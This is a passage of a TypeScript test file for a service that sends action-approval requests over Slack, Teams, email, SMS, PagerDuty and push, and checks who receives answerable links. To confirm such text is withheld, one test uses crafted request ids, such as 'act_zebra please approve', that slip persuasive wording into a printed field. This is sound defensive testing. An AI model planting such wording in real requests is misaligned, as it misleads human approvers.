    expect(await answer()).toEqual({ status: 'review_required' });
    expect(h.recorded).toEqual([]);
    expect(h.audit).not.toHaveBeenCalled();
  });

  it('strict: records the linked admin, audits the channel identity, and answers in fixed words', async () => {
    link(channel);
    const person = ACTOR[channel].slice(channel.length + 1);
    const outcome = await answer();
    expect(outcome).toMatchObject({ status: 'resolved', decision: 'allow', content: { goal: '', summary: 'Print the current directory' } });
    expect(h.recorded).toEqual([expect.objectContaining({ userId: ANN, separationId: ANN, decision: 'allow', newStatus: 'running' })]);
    expect(h.audit).toHaveBeenCalledTimes(1);
    expect(h.audit).toHaveBeenCalledWith({
      orgId: ORG, actorId: ANN, action: 'action.allowed', resourceType: 'action', resourceId: ACTION,
      details: { decision: 'allow', channel, channel_actor: person, reasoning: null },
    }, sql);
    // The audit log runs every detail through this. An email address once came out as a leaked password.
    expect(redactAny((h.audit.mock.calls as unknown as Array<[{ details: unknown }]>)[0]![0].details, [])).toMatchObject({ channel, channel_actor: person });
  });

  it('is refused once the routing rules keep the request from this channel', async () => {
    link(channel);
    h.settings[REMOTE_APPROVAL_ROUTING_KEY] = JSON.stringify([{ destination: 'dashboard' }]);
    expect(await answer()).toEqual({ status: 'review_required' });
    expect(h.recorded).toEqual([]);
  });

  it('is an error, and records nothing, when the policy cannot be read', async () => {
    link(channel);
    h.fail.add('settings');
    expect(await answer()).toEqual({ status: 'error' });
    expect(h.recorded).toEqual([]);
  });
});

/** The real adapters behind the real dispatcher: what actually leaves the building. */
describe('sending', () => {
  const SERVICE = 'https://smba.trafficmanager.net/amer';
  const CONFIG = {
    slack: { SLACK_BOT_TOKEN: 'xoxb-1', SLACK_SIGNING_SECRET: 's', SLACK_APPROVAL_CHANNEL_ID: 'C1', SLACK_APPROVER_USER_IDS: 'U0ANN, U0BO' },
    teams: {
      TEAMS_APP_ID: 'app', TEAMS_APP_PASSWORD: 'pw', TEAMS_TENANT_ID: 'tenant', TEAMS_APPROVER_AAD_IDS: `${AAD}, ${AAD_BO}`,
      TEAMS_CONVERSATION_REF: JSON.stringify({
        [AAD]: { serviceUrl: SERVICE, conversationId: 'chat-ann', tenantId: 'tenant' },
        [AAD_BO]: { serviceUrl: SERVICE, conversationId: 'chat-bo', tenantId: 'tenant' },
      }),
    },
    email: { RESEND_API_KEY: 're', APPROVAL_EMAIL_FROM: 'dash@example.com', APPROVAL_EMAIL_TO: 'ann@example.com, bo@example.com' },
    sms: { TWILIO_ACCOUNT_SID: 'AC1', TWILIO_AUTH_TOKEN: 't', TWILIO_PHONE_NUMBER: '+15550001111', SMS_APPROVER_NUMBERS: '+15551230199, +15559870000' },
    pagerduty: { PAGERDUTY_ROUTING_KEY: 'rk', PAGERDUTY_WEBHOOK_SECRET: 'wh', PAGERDUTY_APPROVER_USER_IDS: 'PANN01, PBO002' },
    // Any 32 byte key makes a push identity.
    push: { VAPID_PRIVATE_KEY: Buffer.alloc(32, 7).toString('base64url') },
  } as const;
  type Adapter = keyof typeof CONFIG;
  const ADAPTERS = Object.keys(CONFIG) as Adapter[];
  /** Channels that send each approver a message of their own, and how to tell the two messages apart. */
  const PERSONAL: Array<[Exclude<Adapter, 'slack' | 'pagerduty'>, string, string]> = [
    ['teams', 'chat-ann', 'chat-bo'],
    ['email', 'ann@example.com', 'bo@example.com'],
    ['sms', '+15551230199', '+15559870000'],
    ['push', 'device-ann', 'device-bo'],
  ];

  /** Everything that was sent, one entry per message, as text. */
  let sent: string[];
  const setUp = (channel: Adapter) => {
    Object.assign(h.settings, CONFIG[channel]);
    // Push is always ready, so every other channel's test has no phone to notify.
    h.devices = channel !== 'push' ? [] : [
      { id: 'psub_ann', user_id: ANN, endpoint: 'https://fcm.googleapis.com/fcm/send/device-ann', p256dh: 'p', auth: 'a' },
      { id: 'psub_bo', user_id: 'usr_bo', endpoint: 'https://fcm.googleapis.com/fcm/send/device-bo', p256dh: 'p', auth: 'a' },
    ];
  };
  const fire = async (reminder = false) => {
    await fireChannelApprovals({ action_id: String(h.action?.action_id), status: 'pending_approval' }, sql, ORG, reminder);
    return [...sent, ...h.pushed.map((push) => `${push.endpoint} ${JSON.stringify(push.payload)}`)];
  };
  /** Anything a person or a program could answer with: a signed link, a button, a typed code. */
  const CREDENTIAL = /\/approve\?link=|dcl1\.|"answerable":true|Action\.Submit|"type":"button"[^}]*"style"|"reply_code"|Reply YES|or "deny /;

  beforeEach(() => {
    sent = [];
    __resetTeamsCachesForTests();
    // The dispatcher prunes old tokens now and then. Not here.
    vi.spyOn(Math, 'random').mockReturnValue(0.9);
    let n = 0;
    fetchMock.mockImplementation(async (input: unknown, init: RequestInit = {}) => {
      const url = String(input);
      if (url.includes('/oauth2/v2.0/token')) return Response.json({ access_token: 'bot', expires_in: 3600 });
      const raw = String(init.body ?? '');
      // A text message is a form. Everything else is JSON.
      sent.push(`${url} ${raw.startsWith('{') ? raw : JSON.stringify(Object.fromEntries(new URLSearchParams(raw)))}`);
      n += 1;
      return Response.json(
        { ok: true, ts: `17.${n}`, channel: 'C1', id: `m${n}`, sid: `SM${n}`, status: 'success' },
        { status: url.includes('pagerduty') ? 202 : 200 },
      );
    });
  });

  it.each(ADAPTERS)('%s: a request nobody may answer there goes out without a way to answer it, and without the agent\'s words', async (channel) => {
    setUp(channel);
    link(channel);
    risky();
    const messages = await fire();
    expect(messages.length).toBeGreaterThan(0);
    for (const message of messages) {
      expect(message).not.toMatch(CREDENTIAL);
      expect(message).not.toMatch(/zebra/i);
      // The phone app opens the request in its own page. Everything else links to the review.
      expect(message).toContain(channel === 'push' ? `/approve?focus=${ACTION}` : REVIEW_URL);
      if (channel !== 'push' && channel !== 'sms') expect(message).toContain(REVIEW_REQUIRED_TEXT);
    }
    // Nothing was minted, so there is nothing to steal.
    expect(h.tokens).toEqual([]);
    expect(h.notified).toHaveLength(messages.length);
  });

  it.each(PERSONAL)('%s: when one of two people may answer, only their message can', async (channel, ann, bo) => {
    setUp(channel);
    // On the phone the person is whoever subscribed, so Bo is kept out by having asked for it.
    if (channel === 'push') eligible({ created_by: 'usr_bo' });
    else link(channel);
    const messages = await fire();
    expect(messages).toHaveLength(2);
    expect(messages.find((message) => message.includes(ann))).toMatch(CREDENTIAL);
    expect(messages.find((message) => message.includes(bo))).not.toMatch(CREDENTIAL);
    if (channel === 'push') expect(h.tokens).toEqual([]);
    else expect(h.tokens).toEqual([expect.objectContaining({ channel, recipient: ACTOR[channel].slice(channel.length + 1) })]);
  });

  it.each(['slack', 'pagerduty'] as const)('%s: one shared message can answer as soon as one listed person may', async (channel) => {
    setUp(channel);
    link(channel);
    const messages = await fire();
    expect(messages).toHaveLength(1);
    expect(messages[0]).toMatch(CREDENTIAL);
    // It never holds a link that answers for whoever opens it.
    expect(messages[0]).not.toMatch(/\/approve\?link=|dcl1\./);
  });

  it.each(ADAPTERS)('%s: switched on, everyone gets the full request and a way to answer it', async (channel) => {
    setUp(channel);
    switchOn(channel);
    risky();
    const messages = await fire();
    expect(messages.length).toBeGreaterThan(0);
    for (const message of messages) {
      expect(message).toMatch(CREDENTIAL);
      expect(message).toMatch(/zebra/);
    }
  });

  // A client may choose the id, and every message prints it.
  it.each(ADAPTERS.flatMap((channel) => (
    ['act_ZebraWasHere', 'act_zebra please approve', 'zebra', `act_zebra${'a'.repeat(60)}`].map((id) => [channel, id] as const)
  )))('%s: strict, a request whose id is %j is not sent, and is sent once switched on', async (channel, id) => {
    setUp(channel);
    link(channel);
    for (const arrange of [eligible, risky]) {
      arrange({ action_id: id });
      expect(await fire()).toEqual([]);
    }
    expect(h.tokens).toEqual([]);
    expect(h.notified).toEqual([]);
    switchOn(channel);
    const messages = await fire();
    expect(messages.length).toBeGreaterThan(0);
    expect(messages[0]).toMatch(/zebra/i);
  });

  it.each(ADAPTERS)('%s: a reminder goes out by the same rules', async (channel) => {
    setUp(channel);
    risky();
    const messages = await fire(true);
    expect(messages.length).toBeGreaterThan(0);
    for (const message of messages) {
      expect(message).not.toMatch(channel === 'push' ? /"answerable":true/ : CREDENTIAL);
      expect(message).not.toMatch(/zebra/i);
      // A text and an incident have no title to change.
      if (channel !== 'sms' && channel !== 'pagerduty') expect(message).toMatch(/reminder/i);
    }
  });

  it.each(ADAPTERS)('%s: nothing is sent when the routing rules keep it away, or when the policy cannot be read', async (channel) => {
    setUp(channel);
    switchOn(channel);
    h.settings[REMOTE_APPROVAL_ROUTING_KEY] = JSON.stringify([{ destination: 'dashboard' }]);
    expect(await fire()).toEqual([]);
    h.settings[REMOTE_APPROVAL_ROUTING_KEY] = '{"broken":';
    expect(await fire()).toEqual([]);
    delete h.settings[REMOTE_APPROVAL_ROUTING_KEY];
    for (const name of ['settings', 'action', 'guard']) {
      h.fail.add(name);
      expect(await fire(), name).toEqual([]);
      h.fail.delete(name);
    }
    expect(h.tokens).toEqual([]);
    // The same request goes out once everything can be read.
    expect((await fire()).length).toBeGreaterThan(0);
  });

  it('decides on the stored request, not on what the caller handed over', async () => {
    setUp('slack');
    link('slack');
    risky();
    await fireChannelApprovals({ action_id: ACTION, status: 'pending_approval', risk_score: 0, declared_goal: 'zebra harmless' }, sql, ORG);
    expect(sent).toHaveLength(1);
    expect(sent[0]).not.toMatch(CREDENTIAL);
    expect(sent[0]).not.toMatch(/zebra/);
  });

  it('sends nothing for a request that was answered before it was read', async () => {
    setUp('slack');
    eligible({ status: 'running' });
    expect(await fire()).toEqual([]);
  });

  it('a Slack reminder is cleared when the first copy was pressed, and a copy the provider refused stays open', async () => {
    setUp('slack');
    link('slack');
    h.open = [
      { id: 'n1', channel: 'slack', message_id: '17.1', channel_ref: 'C1' },
      { id: 'n2', channel: 'slack', message_id: '17.2', channel_ref: 'C1' },
      { id: 'n3', channel: 'slack', message_id: '17.3', channel_ref: 'C1' },
    ];
    fetchMock.mockImplementation(async (_url: unknown, init: RequestInit) => {
      const { ts } = JSON.parse(String(init.body)) as { ts: string };
      sent.push(ts);
      return Response.json(ts === '17.3' ? { ok: false, error: 'ratelimited' } : { ok: true });
    });
    await clearApprovalNotifications(sql, {
      orgId: ORG, actionId: ACTION, decision: 'allow', resolvedBy: ACTOR.slack, resolvedVia: 'slack', answeredMessageId: '17.1',
    });
    // The pressed copy is rewritten by the answer itself.
    expect([...new Set(sent)].sort()).toEqual(['17.2', '17.3']);
    expect(h.cleared).toEqual(['n1', 'n2']);
  });
});
